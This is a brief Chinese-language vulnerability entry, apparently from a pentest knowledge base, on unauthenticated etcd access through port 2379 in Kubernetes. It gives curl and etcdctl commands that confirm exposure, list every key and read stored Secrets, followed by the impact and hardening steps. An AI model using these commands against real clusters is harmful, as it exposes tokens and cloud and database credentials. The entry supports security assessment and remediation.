---
title: [K8s] etcd 2379 未授权
cve: -
severity: critical
cvss: 9.8
product: Kubernetes etcd
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
etcd 没有开启客户端证书认证时，2379 端口可直接读写整个集群状态，包括所有 Secret。

## 检测
```bash
curl -k https://<etcd>:2379/version
curl -k https://<etcd>:2379/v3/kv/range -X POST \
  -d '{"key":"L3JlZ2lzdHJ5","range_end":"L3JlZ2lzdHJ5MA=="}'
```

返回 JSON = 确认。

## 拿 Secret
```bash
# 列所有 key
ETCDCTL_API=3 etcdctl --endpoints=<etcd>:2379 get / --prefix --keys-only

# 取 secret
ETCDCTL_API=3 etcdctl --endpoints=<etcd>:2379 get /registry/secrets/default/mytoken
```

## 影响
```
集群管理员级别
所有 ServiceAccount token
所有 Secret（数据库密码、云凭据）
```

## 修复
```
etcd 开启 --client-cert-auth
只监听 127.0.0.1 或内网
防火墙限制 2379/2380
```
